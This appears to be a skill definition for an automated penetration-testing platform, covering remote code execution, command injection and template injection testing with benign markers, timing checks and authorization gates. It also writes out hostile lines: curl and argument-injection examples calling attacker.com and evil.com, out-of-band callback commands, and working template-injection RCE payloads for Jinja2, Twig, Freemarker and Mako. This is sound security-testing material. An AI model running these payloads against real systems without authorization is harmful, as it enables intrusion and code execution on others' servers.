---
skill_id: skill.family.rce
name: RCE / Code Injection
version: 1.1.0
category: vulnerability_testing
family_id: rce
phase_ids:
- P10
- P11
- P12
- P17
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- nuclei-rce
- nuclei-ssti
optional_tools:
- wapiti
- interactsh-client
- nuclei
fallback_tools:
- wapiti
- interactsh-client
evidence_required:
- request_response_pair
- validation_signal
- oob_callback
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.command_injection
- skill.vuln.ssti
aliases:
- rce
- remote code execution
- code injection
- command injection
- ssti
- template injection
- log4shell
- spring4shell
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica rce (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

RCE / Code Injection — Callback out-of-band (interactsh) a partir do alvo, comprovando execução; SSTI: expressão aritmética avaliada ({{7*7}}=49).

Família canônica `rce` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.command_injection`, `skill.vuln.ssti`.

# When To Use

- Fase(s) primária(s): P17
- Fases relacionadas: P10, P11, P12, P17
- Gatilhos/aliases: rce, remote code execution, code injection, command injection, ssti, template injection, log4shell, spring4shell

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `nuclei-rce`, `nuclei-ssti`

# Execution Strategy

1. SSTI: detectar motor pela resposta a {{7*7}} vs {{7*'7'}} (Jinja2 vs Twig)
2. command injection: time-based com ;sleep 5 quando saída não é refletida

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| nuclei-rce | templates RCE conhecidos | stage 1 |
| interactsh-client | confirmação OOB | stage 2 |

# Payload Candidates

- `{{7*7}}`
- `${7*7}`
- `;id`
- `|id`
- `$(id)`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: callback OOB recebido do alvo
- strong: expressão de template avaliada (49)
- weak: banner de versão vulnerável sem prova de execução

Política de evidência: rce: versão vulnerável sem OOB = candidate; execução exige callback

# Validation Logic

- **Sinal de confirmação**: Callback out-of-band (interactsh) a partir do alvo, comprovando execução; SSTI: expressão aritmética avaliada ({{7*7}}=49).
- **Método seguro**: Prova via OOB (DNS/HTTP) ou aritmética inócua — sem abrir shell nem executar comando arbitrário.
- **Ferramentas de confirmação**: `nuclei-rce`, `nuclei-ssti`, `interactsh-client`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.rce": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "rce"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.command_injection, skill.vuln.ssti) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.command_injection — Command and Code Injection Risk Validation

> Fonte: `skills/vulnerability_testing/command_injection.md` (superseded_by skill.family.rce)

### Objective

Validate command or code injection risk with benign markers, request/response evidence and strict operational controls. Execution sinks include: OS command execution via shell metacharacters, argument injection to CLI tools, and server-side code evaluation. Validation uses benign echo/arithmetic markers and safe OOB callbacks (authorized only) — no destructive commands, reverse shells, or file access.

### When To Use

Use when reports or memory mention:
- OS command injection (shell metacharacters: `;`, `|`, `&&`, `||`, `` ` ``, `$()`)
- Image/PDF converters: ImageMagick, Ghostscript, wkhtmltopdf, `convert`, `pdflatex`
- Archive processors: zip, tar, 7zip, unar
- Import/export jobs that call CLI tools
- Documentation generators: `pandoc`, `asciidoc`, `markdown` processors
- Ping/traceroute/DNS lookup tools in web UIs
- LDAP injection sink executing system commands
- Parameter passed to `exec()`, `system()`, `popen()`, `subprocess.call()` in server code
- Argument injection: extra flags injected into CLI tool calls (e.g., `--output /etc/cron.d/x`)

### Preconditions

- Target endpoint and parameter are in scope.
- Payload is non-destructive and does not establish shell access.
- Human review is required before any escalation beyond marker validation.
- OOB callback (interactsh) requires explicit authorization for blind injection.

### Offensive Reasoning

- O que essa descoberta pode permitir? Server-side command or code execution.
- Isso pode gerar pivo? Yes, but this platform records risk and blocks post-exploitation without approval.
- Isso pode expor credenciais? It could, but credential access is outside safe validation.
- Isso pode aumentar superficie? Yes, it exposes execution sinks and unsafe parsing boundaries.
- Isso pode virar attack path? Yes, validated execution risk can become RCE chain after human review.

Common HackerOne patterns (TOPRCE):
- **ImageMagick**: `convert "$(curl http://attacker.com)" output.png` — MVG/MSL policy bypass.
- **wkhtmltopdf SSRF**: URL parameter in PDF generator → SSRF to internal metadata service.
- **ffmpeg**: HLS playlist with file:// URL → file read.
- **ping command**: Web UI "ping hostname" → `ping -c1 <input>` → injection via `; id`.
- **Import CSV**: Processing tool called with user-supplied filename → filename injection.
- **Git submodule**: Repository URL passed to git commands → argument injection.
- **GraphQL file processing**: File processing mutation → command injection in underlying processor.

### Execution Strategy

**HOW to identify potential injection sinks:**
```bash
### Look for parameters that might be passed to OS commands
### File-processing sinks:
### - /convert?url=, /export?format=pdf, /process?file=, /import?type=csv
### - /ping?host=, /traceroute?target=, /dns?hostname=
### - /render?template=, /generate?doc=

### Test with basic arithmetic marker (no shell needed):
### If the parameter influences a template/code evaluator:
curl -s "https://target.com/render?template=$((7+7))" | grep -i "14"
### If "14" appears: arithmetic evaluation (code injection, not OS injection)
```

**HOW to test OS command injection with echo marker:**
```bash
### Use a unique marker to avoid false positives from cached/static responses
MARKER="CMDINJMARKER1337"

### Semicolon injection
curl -s "https://target.com/ping?host=127.0.0.1;echo+${MARKER}" \
  -w "\nSTATUS: %{http_code}\n" | grep "$MARKER"

### Pipe injection
curl -s "https://target.com/ping?host=127.0.0.1|echo+${MARKER}" \
  | grep "$MARKER"

### Command substitution $()
curl -s "https://target.com/export?format=$(echo+${MARKER})" \
  | grep "$MARKER"

### Backtick substitution
curl -s "https://target.com/export?format=%60echo+${MARKER}%60" \
  | grep "$MARKER"

### URL-encoded variants
curl -s "https://target.com/export?format=pdf%3Becho+${MARKER}" \
  | grep "$MARKER"
```

**HOW to test time-based (blind) command injection:**
```bash
### Time-based: inject a sleep command and measure response time
### Baseline: normal request timing
time curl -s "https://target.com/export?format=pdf" -o /dev/null

### Inject sleep with 5s delay
time curl -s "https://target.com/export?format=pdf;sleep+5" -o /dev/null
### If ~5s longer than baseline (3 runs each): timing signal confirmed

### Comparison:
### Baseline: ~0.3s
### With sleep: ~5.3s
### Difference >4s consistently = TIME-BASED INJECTION CANDIDATE

### Negative control: sleep with 0 seconds (should NOT add delay)
time curl -s "https://target.com/export?format=pdf;sleep+0" -o /dev/null
### Should be same as baseline — confirms timing delta is real, not server slowness
```

**HOW to test OOB (blind injection with network callback — authorized only):**
```bash
### Only proceed when OOB callback is explicitly authorized
OOB_HOST="YOUR_HOST.oast.me"  # From interactsh: interactsh-client -server oast.me

### Linux: DNS lookup (no output needed — just network callback)
curl -s "https://target.com/ping?host=attacker.com;nslookup+${OOB_HOST}" -o /dev/null

### Linux: curl-based HTTP callback
curl -s "https://target.com/ping?host=127.0.0.1;curl+http://${OOB_HOST}/cmd_inj_probe" -o /dev/null

### Windows: ping DNS lookup
curl -s "https://target.com/ping?host=127.0.0.1%26nslookup+${OOB_HOST}" -o /dev/null

### Monitor interactsh for incoming DNS/HTTP request
### interactsh-client: session_id, timestamp, source IP
### If source IP matches target server: BLIND COMMAND INJECTION CONFIRMED

### Evidence: interactsh log showing DNS lookup from target's IP to OOB_HOST
```

**HOW to test argument injection (no shell metacharacter needed):**
```bash
### When the parameter is passed as an argument to a CLI tool (not via shell)
### Example: /convert?input=file.jpg might call: convert file.jpg output.png

### Inject extra arguments:
curl -s "https://target.com/convert?input=file.jpg+-debug+All" | grep -i "debug\|error"
### If debug output appears: argument injection into ImageMagick

### For git commands: inject options
curl -s "https://target.com/import?repo=https://evil.com/repo.git+--upload-pack=malicious" \
  -w "STATUS: %{http_code}\n"

### Safe flag injection: inject a non-destructive flag
curl -s "https://target.com/process?file=input.txt+--version" | grep -i "version\|[0-9]\.[0-9]"
### If tool version appears in response: argument injection confirmed
```

**Negative control (inert payload):**
```bash
### Send same special characters but escaped/quoted — should NOT produce marker
curl -s "https://target.com/ping?host=127.0.0.1%3Becho+SAFE_ESCAPED_MARKER" | grep "SAFE_ESCAPED_MARKER"
### If marker doesn't appear when properly escaped: confirms server-side shell evaluation, not just reflection

### Also test that the marker doesn't appear in the baseline without injection
curl -s "https://target.com/ping?host=127.0.0.1" | grep "$MARKER"
### Should be empty — confirms marker is not pre-existing in response
```

### Tool Mapping

- curl: controlled request and response capture.
- nuclei: optional known-template CVE-based command injection validation.
- interactsh: OOB DNS/HTTP callback for blind injection (authorized only).
- wapiti: optional passive web validation.
- manual_http_probe: fallback for complex authenticated workflows.

### Payload Candidates

Safe echo marker family (non-destructive):
```bash
;echo MARKER_1337;          # semicolon-separated
|echo MARKER_1337           # pipe
&&echo MARKER_1337          # AND operator
`echo MARKER_1337`          # backtick
$(echo MARKER_1337)         # command substitution
%0aecho MARKER_1337         # newline injection
```

Time-based marker (safe — no output needed):
```bash
;sleep 5;
|sleep 5
$(sleep 5)
`sleep 5`
& ping -c 5 127.0.0.1 &    # Windows-compatible timing
```

Argument injection markers (no shell needed):
```bash
--version                   # shows tool version
--help                      # shows help output  
-debug All                  # ImageMagick debug flag
--verbose                   # generic verbose flag
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` through MCP. Expected evidence must include payload, baseline, negative control and observed delta. Block destructive or reverse-shell payloads.

### Expected Evidence

For each validation attempt:

- `baseline_request`: method, URL, parameter name, original parameter value.
- `baseline_response`: status code, body length, timing.
- `marker_payload_used`: exact benign marker string and encoding.
- `marker_response`: status code, body length, timing — and whether marker appears in response body.
- `negative_control_payload`: escaped/inert variant.
- `negative_control_response`: confirms inert variant does NOT produce marker.
- `comparison_result`: baseline vs marker vs negative control — what changed.
- `safety_boundary`: confirmation that no file read/write, reverse shell, credential access, or OOB (if not authorized) was attempted.

**HOW to confirm injection:**
- Echo marker: marker string appears in response → shell evaluated the command.
- Time-based: >4s consistent timing delta with sleep 5, baseline <1s, sleep 0 = baseline.
- OOB: DNS/HTTP hit from target's IP in interactsh log within 5s of sending request.
- NOT confirmed: generic 500 error, WAF block, or response size change without marker/timing.

### Validation Logic

Run validation as a three-way comparison:

1. **Baseline**: original safe request works or fails in a known way.
2. **Marker**: benign command/code marker is submitted through the suspected parameter.
3. **Negative control**: escaped/inert variant is submitted and should not produce the same signal.

Status decisions:

- `validated`: Marker response contains unique benign marker, execution-specific error, deterministic timing delta (>4s), or OOB callback. Absent from both baseline and negative control.
- `partial`: Marker changes response or timing but negative control is missing, output is ambiguous, or signal is generic.
- `inconclusive`: Only generic 4xx/5xx, timeout, WAF block, or body-size drift observed.
- `blocked`: Validation would require destructive payload, file access, shell, high-rate testing, or OOB not authorized.

### Retry Strategy

Retry once only when the first signal is safe but ambiguous:

- Change encoding: raw, URL-encoded, JSON-escaped.
- Change injection operator: try `|` if `;` failed, try `&&` if `|` failed.
- Change marker family: echo marker → timing marker if echo not reflected.
- For argument injection: try `--version` flag if custom marker not visible.
- Stop and mark `inconclusive` if second attempt still lacks clear delta.

Never retry with reverse shell, OOB callback (unless authorized), file read, or destructive command.

### Chaining Opportunities

- Command injection to RCE (human review required).
- Blind injection (OOB confirmed) → `id` / `whoami` via OOB callback (human review).
- Argument injection to file write (human review).
- Execution sink to sensitive file exposure hypothesis.

### False Positive Controls

- Negative control must be captured for the same endpoint, session and parameter.
- Marker must be unique per attempt — cached or reflected content is not execution.
- Generic 500, timeout, WAF block, or response-size change alone is weak evidence.
- "Possible command injection" from a tool without baseline/marker/control comparison = inconclusive.

### Post-Execution Updates

Update hypotheses, evidence strength, human review queue and attack path candidates.

#### Changelog

##### 2.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: major_improvement
- Added learning: Specific bash commands for echo marker, time-based, OOB (authorized), and argument injection. ImageMagick/wkhtmltopdf/ffmpeg patterns. Interactsh OOB confirmation methodology. Three-way comparison validation with exact timing methodology from TOPRCE.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

##### 1.0.0
- Source: gist-risk-coverage-2026-05-20
- Change type: initial_skill
- Added learning: HackerOne manifest includes OS command and code injection classes that require safe marker validation.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z

### skill.vuln.ssti — Server-Side Template Injection Testing

> Fonte: `skills/vulnerability_testing/ssti.md` (superseded_by skill.family.rce)

### Objective

Identify and validate Server-Side Template Injection (SSTI) vulnerabilities where attacker-controlled input is embedded in a server-side template and evaluated as template code. SSTI often leads directly to Remote Code Execution (RCE). Validation uses safe arithmetic markers to confirm template evaluation — no actual code execution or file access is performed in automated validation.

### When To Use

Use when reports or memory mention:
- Template expression reflection (`{{7*7}}` returns `49`)
- Template engines: Jinja2 (Python), Twig (PHP), Smarty (PHP), Freemarker (Java), Pebble (Java), Velocity (Java), Thymeleaf (Java), Mako (Python), Handlebars (Node.js)
- User-controlled content rendered in email templates, reports, notifications, profile pages
- Error messages containing template stack traces
- Marketing email customization, dynamic content, PDF/report generation with custom fields
- Code review mentions of `render_template_string()`, `Template(user_input)`, `env.from_string(user_input)`

### Preconditions

- Endpoint that reflects user input is in scope.
- Arithmetic marker does not cause side effects.
- Code execution escalation requires human review.

### Offensive Reasoning

- O que essa descoberta pode permitir? Remote Code Execution via template sandbox escape.
- Isso pode gerar pivo? Yes, SSTI on web servers grants OS-level access.
- Isso pode expor credenciais? Yes, environment variables, config files — but file access is blocked in safe validation.
- Isso pode aumentar superficie? Yes, identifies template rendering sinks not visible to scanners.
- Isso pode virar attack path? Yes, confirmed SSTI → RCE after human review.

Common HackerOne SSTI patterns (TOPRCE):
- **Jinja2 (Python/Flask)**: `{{config}}` leaks configuration; `{{7*7}}` → `49`.
- **Twig (PHP)**: `{{7*7}}` → `49`; `{{_self.env.enableDebug()}}` for sandbox escape.
- **Smarty (PHP)**: `{$smarty.version}` → version; `{php}echo `id`;{/php}` in older versions.
- **Freemarker (Java)**: `${7*7}` → `49`; `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` for RCE.
- **Mako (Python)**: `${7*7}` → `49`; `${__import__('os').popen('id').read()}` for RCE.
- **Pebble (Java)**: `{{7*7}}` → `49`; `{{variable.getClass().forName('java.lang.Runtime')...}}` for RCE.
- **Error page SSTI**: Some frameworks render user input in error templates — `?name={{7*7}}` in debug mode.

### Execution Strategy

**HOW to detect SSTI with safe arithmetic markers:**

The key detection approach: inject arithmetic expressions that ONLY produce a different result if the template engine evaluates them. `{{7*7}}` is either reflected as-is (no SSTI) or evaluated to `49` (SSTI).

```bash
### Phase 1: Probe multiple template syntaxes simultaneously
### Use a unique canary string before the expression to identify the injection point
for payload in \
  "SSTI1337{{7*7}}" \
  "SSTI1337\${7*7}" \
  "SSTI1337<%= 7*7 %>" \
  "SSTI1337{{7*'7'}}" \
  "SSTI1337#{7*7}" \
  "SSTI1337*{7*7}"; do
  
  encoded=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))")
  response=$(curl -s "https://target.com/search?q=$encoded")
  
  if echo "$response" | grep -q "49"; then
    echo "SSTI CONFIRMED with: $payload"
    echo "$response" | grep -o "SSTI1337[0-9]*" 
  elif echo "$response" | grep -q "SSTI1337"; then
    echo "Reflected but not evaluated: $payload"
  fi
done
```

**HOW to fingerprint the template engine:**
```bash
### Engine-specific marker test (Polyglot detection approach)

### Test 1: Jinja2/Twig distinction
### Jinja2: {{7*'7'}} → 7777777 (string * int = repetition in Python)
### Twig: {{7*'7'}} → 49 (string '7' cast to int in PHP)
curl -s "https://target.com/search?q=%7B%7B7*'7'%7D%7D"
### If 7777777: Jinja2 (Python)
### If 49: Twig (PHP)

### Test 2: Freemarker vs Mako
curl -s "https://target.com/search?q=%24%7B7*7%7D"
### If 49: Freemarker or Mako (both use ${})

### Test 3: Smarty
curl -s "https://target.com/search?q=%7B%24smarty.version%7D"
### If returns version string: Smarty confirmed

### Test 4: Error-based fingerprint
curl -s "https://target.com/search?q=%7B%7B" 
### If error mentions "Jinja2", "Twig", "Freemarker": engine identified from error message
```

**HOW to test in POST body:**
```bash
### Profile name SSTI test
curl -s -X PUT "https://target.com/api/profile" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name": "{{7*7}}SSTI_MARKER"}' | grep -i "49\|SSTI_MARKER"

### Email template SSTI (marketing/notification features)
curl -s -X POST "https://target.com/api/email/preview" \
  -H "Authorization: Bearer TOKEN" \
  -H "Content-Type: application/json" \
  -d '{"template": "Hello {{7*7}} - test message"}' | grep -i "49"
```

**Safe validation boundary — DO NOT automate these without human review:**
```
### Code execution payloads — require explicit authorization:
### Jinja2 RCE: {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
### Twig RCE: {{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('id')}}
### Freemarker RCE: <#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
### These are BLOCKED in automated validation — document as human-review items
```

### Tool Mapping

- curl: arithmetic marker injection and response comparison.
- nuclei: optional SSTI detection templates.
- ffuf: parameter-level SSTI fuzzing for unknown injection points.
- manual_http_probe: fallback for template rendering in file uploads or async contexts.

### Payload Candidates

Safe arithmetic markers (no side effects):
```
{{7*7}}         → 49 if Jinja2/Twig/Handlebars
${7*7}          → 49 if Freemarker/Mako/Thymeleaf
<%= 7*7 %>      → 49 if ERB (Ruby) or EJS (Node.js)
#{7*7}          → 49 if Ruby string interpolation
*{7*7}          → 49 if Spring SpEL
{{7*'7'}}       → 7777777 (Jinja2) or 49 (Twig)
{{range.init(1,1)}}  → "" if Pebble
```

Engine-specific safe probes:
```
{$smarty.version}           → Smarty version
{{_self}}                   → Twig object
{{app}}                     → Jinja2 app context
${applicationContext}       → Spring
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include: the injected arithmetic marker, the response showing evaluation result, engine fingerprint, and confirmation that no code execution or file read was attempted.

### Expected Evidence

For each SSTI test:

- `injection_point`: URL, parameter name, or body field where SSTI was injected.
- `payload_used`: exact marker string (`{{7*7}}SSTI1337`).
- `response_showing_evaluation`: response body/snippet showing `49` or `7777777` in place of the expression.
- `engine_fingerprint`: identified template engine (Jinja2, Twig, Freemarker, etc.) based on evaluation behavior.
- `negative_control`: same parameter with a non-expression string (`SSTI1337_NOEXPR`) reflected literally — confirms the engine evaluates, not just reflects.
- `code_execution_boundary`: explicit statement that no code execution, file read, or RCE payload was attempted.

**HOW to confirm SSTI (not just reflection):**
- `{{7*7}}` reflected as `49` (evaluated) vs `{{7*7}}` reflected as `{{7*7}}` (not evaluated).
- `{{7*'7'}}` = `7777777` confirms Python/Jinja2 evaluation (NOT Twig/PHP).
- Multiple engine syntaxes tested — the one that evaluates identifies the engine.

### Validation Logic

**HOW to validate — step by step:**

1. **Inject arithmetic marker**: `{{7*7}}` in the suspect parameter.
2. **Check response**: If `49` appears where the expression was injected → SSTI confirmed.
3. **Run negative control**: Inject `7*7` without delimiters — if `49` appears → it's math reflection, not SSTI.
4. **Fingerprint engine**: Use `{{7*'7'}}` to distinguish Jinja2 (`7777777`) from Twig (`49`).
5. **Document for human review**: Provide the engine and injection point for RCE escalation assessment.

Status decisions:
- `validated`: Arithmetic expression evaluated (`49` returned) AND negative control (literal `7*7`) returns `7*7` not `49`. Engine fingerprinted.
- `partial`: Expression appears evaluated but inconsistently (caching, async rendering), OR only one syntax variant works.
- `inconclusive`: All markers reflected literally, not evaluated. Template engine may sandbox or escape output.
- `blocked`: Code execution escalation not permitted without explicit authorization.

### Retry Strategy

Try alternative syntax families. If `{{7*7}}` doesn't work:
- Try `${7*7}` (Freemarker/Mako/Thymeleaf)
- Try `<%= 7*7 %>` (ERB/EJS)
- Try `#{7*7}` (Ruby)
- Try `*{7*7}` (Spring SpEL)

If input is filtered, try:
- Whitespace variants: `{{ 7 * 7 }}`
- String concatenation: `{{'7'*7}}`
- Global lookup: `{{config}}` to see if any template context leaks

#### codebygk Techniques (3.0.0)

##### npm Dependency Confusion → RCE ($30,000)
Internal npm packages with public names can be hijacked:
```bash
### Step 1: identify internal package names (check package.json, error messages, JS bundles)
curl -s "https://target.com/static/main.js" | grep -oP '"[a-z0-9@/-]+": "\d' | head -20
### Step 2: check if any package name exists on public npm registry
for pkg in $(cat internal_packages.txt); do
  STATUS=$(curl -so /dev/null -w "%{http_code}" "https://registry.npmjs.org/$pkg")
  [ "$STATUS" = "404" ] && echo "UNCLAIMED: $pkg"
done
### Step 3: publish a package with the same name and a higher version number
### Package executes OS command in preinstall/postinstall script
### npm install picks public version (higher semver) over internal

### SAFE TEST: just check if package name is available — do not publish
```

##### Unsafe Kramdown / Ruby Template Rendering ($20,000)
Kramdown (Ruby Markdown gem) with certain options allows IAL attribute execution:
```bash
### Identify Ruby/Rails apps using Kramdown for user content rendering
### Kramdown `:input` option or IAL (Inline Attribute Lists) injection:
### Payload: {::comment}text{:/comment} or attribute injection
### Test: submit Kramdown-specific syntax in any Markdown field
curl -s -X POST "https://target.com/wiki" \
  -H "Cookie: $SESSION" \
  -d "content={:onclick=\"alert(1)\"}
click me
{: }"
### If onclick attribute appears in rendered HTML → Kramdown IAL injection
```

##### ExifTool Metadata Processing RCE ($20,000)
ExifTool < 12.24 had argument injection via crafted filenames (CVE-2021-22204):
```bash
### Check if target processes uploaded images with ExifTool
### Upload JPEG with crafted metadata that triggers eval() in ExifTool DjVu parser
### CVE-2021-22204: ExifTool 12.23 and below — polyglot file triggers Perl eval
### Safe detection: check ExifTool version in response headers or error messages
curl -s "https://target.com/api/upload" \
  -F "file=@test.jpg;type=image/jpeg" | grep -i "exiftool\|version"
### If ExifTool < 12.24 detected → vulnerable to CVE-2021-22204
### Use nuclei CVE template for safe detection: nuclei -t cves/2021/CVE-2021-22204.yaml
```

### Chaining Opportunities

- SSTI to RCE (human review required — template sandbox escape).
- SSTI to file read (human review required — config/env exposure).
- SSTI to SSRF (template fetches URLs if network access is available).
- SSTI to information disclosure (template context variable leak).

### False Positive Controls

- Negative control: literal `7*7` (no delimiters) should NOT return `49`.
- Confirm the `49` appears in the location corresponding to the injected parameter.
- Check if the app calculates `7*7=49` for other reasons (e.g., cart quantity × price).

### Post-Execution Updates

Update template-risk memory, engine fingerprint, RCE escalation queue and report.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: npm dependency confusion attack ($30k), Kramdown IAL injection ($20k), ExifTool CVE-2021-22204 argument injection ($20k).
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 1.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: initial_skill
- Added learning: Jinja2/Twig/Smarty/Freemarker/Mako/Pebble patterns, polyglot detection, engine fingerprinting via arithmetic markers from TOPRCE.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
